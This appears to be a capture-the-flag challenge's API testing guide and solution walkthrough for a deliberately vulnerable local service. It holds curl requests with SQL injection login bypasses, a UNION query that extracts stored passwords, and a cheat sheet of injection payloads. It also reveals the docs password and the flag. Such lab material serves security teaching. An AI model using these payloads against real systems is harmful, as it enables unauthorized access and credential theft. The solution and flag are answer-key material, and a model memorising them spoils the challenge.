# API Testing Examples

## 1. Public API Info (No Auth Required)

```bash
curl http://localhost:6000/api
```

**Response:**
```json
{
  "message": "CTF Challenge API",
  "version": "1.0",
  "endpoints": {
    "/api": "This endpoint - Public API information",
    "/api/claim": "POST - Submit your claim with player_id",
    "/login": "POST - Login endpoint (try to find vulnerabilities)",
    "/docs": "POST - Documentation (password protected)"
  },
  "hint": "Some endpoints might have vulnerabilities. Happy hacking!"
}
```

---

## 2. Login with SQL Injection (VULNERABLE)

### Normal Login (will fail):
```bash
curl -X POST http://localhost:6000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": "wrongpassword"}'
```

### SQL Injection Bypass:
```bash
curl -X POST http://localhost:6000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin'\'' OR '\''1'\''='\''1'\'' --", "password": "anything"}'
```

**Or:**
```bash
curl -X POST http://localhost:6000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "'\'' OR 1=1 --", "password": "anything"}'
```

**Success Response:**
```json
{
  "success": true,
  "message": "Login successful",
  "user": {
    "id": 1,
    "username": "admin",
    "role": "admin"
  }
}
```

### Extract Data with UNION:
```bash
curl -X POST http://localhost:6000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "'\'' UNION SELECT id, username, password, role FROM users --", "password": "anything"}'
```

---

## 3. Access Documentation (PASSWORD REQUIRED - NO BYPASS)

### Without Password:
```bash
curl -X POST http://localhost:6000/docs \
  -H "Content-Type: application/json" \
  -d '{}'
```

**Response:**
```json
{
  "error": "Password required"
}
```

### With Wrong Password:
```bash
curl -X POST http://localhost:6000/docs \
  -H "Content-Type: application/json" \
  -d '{"password": "wrongpassword"}'
```

**Response:**
```json
{
  "error": "Invalid password"
}
```

### With Correct Password (from .env):
```bash
curl -X POST http://localhost:6000/docs \
  -H "Content-Type: application/json" \
  -d '{"password": "123"}'
```

**Success Response:**
```json
{
  "documentation": {
    "title": "CTF Backend API Documentation",
    "version": "1.0",
    "description": "This is a CTF challenge API",
    "endpoints": {
      "/login": {
        "method": "POST",
        "description": "Login endpoint - Check for vulnerabilities here!",
        "body": {
          "username": "string",
          "password": "string"
        }
      },
      "/api/claim": {
        "method": "POST",
        "description": "Claim endpoint - Submit your player_id",
        "body": {
          "player_id": "string"
        }
      }
    },
    "hints": {
      "sql_injection": "The /login endpoint might have some security issues...",
      "claim": "You need to be in the players database to claim successfully"
    }
  }
}
```

---

## 4. Claim with Player ID (SECURE - NO SQL INJECTION)

### Valid Claim:
```bash
curl -X POST http://localhost:6000/api/claim \
  -H "Content-Type: application/json" \
  -d '{"player_id": "PLAYER_001"}'
```

**Success Response:**
```json
{
  "success": true,
  "message": "Claim successful!",
  "player_id": "PLAYER_001",
  "claimed_at": "2025-11-12T20:30:00.123456",
  "flag": "FLAG{sql_1nj3ct10n_4nd_auth_byp4ss_ftw}"
}
```

### Already Claimed:
```bash
curl -X POST http://localhost:6000/api/claim \
  -H "Content-Type: application/json" \
  -d '{"player_id": "PLAYER_001"}'
```

**Response:**
```json
{
  "error": "Already claimed",
  "message": "This player has already claimed",
  "claimed_at": "2025-11-12T20:30:00.123456"
}
```

### Invalid Player ID:
```bash
curl -X POST http://localhost:6000/api/claim \
  -H "Content-Type: application/json" \
  -d '{"player_id": "INVALID_ID"}'
```

**Response:**
```json
{
  "error": "Player ID not found in database"
}
```

---

## SQL Injection Cheat Sheet for /login

### Basic Bypasses:
```
' OR '1'='1' --
' OR 1=1 --
admin' --
' OR 'a'='a
') OR ('1'='1
```

### Extract All Users:
```
' UNION SELECT id, username, password, role FROM users --
```

### Find Specific User:
```
admin' AND '1'='1' --
```

---

## CTF Solution Flow

1. **Reconnaissance**: 
   ```bash
   curl http://localhost:6000/api
   ```

2. **Exploit SQL Injection**:
   ```bash
   curl -X POST http://localhost:6000/login \
     -H "Content-Type: application/json" \
     -d '{"username": "'\'' OR 1=1 --", "password": "x"}'
   ```

3. **Access Docs** (need password from .env or SQL injection):
   ```bash
   curl -X POST http://localhost:6000/docs \
     -H "Content-Type: application/json" \
     -d '{"password": "123"}'
   ```

4. **Claim Flag**:
   ```bash
   curl -X POST http://localhost:6000/api/claim \
     -H "Content-Type: application/json" \
     -d '{"player_id": "PLAYER_001"}'
   ```

---

## Valid Player IDs
- PLAYER_001
- PLAYER_002
- PLAYER_003
- CTF_PLAYER_123
- HACKER_456
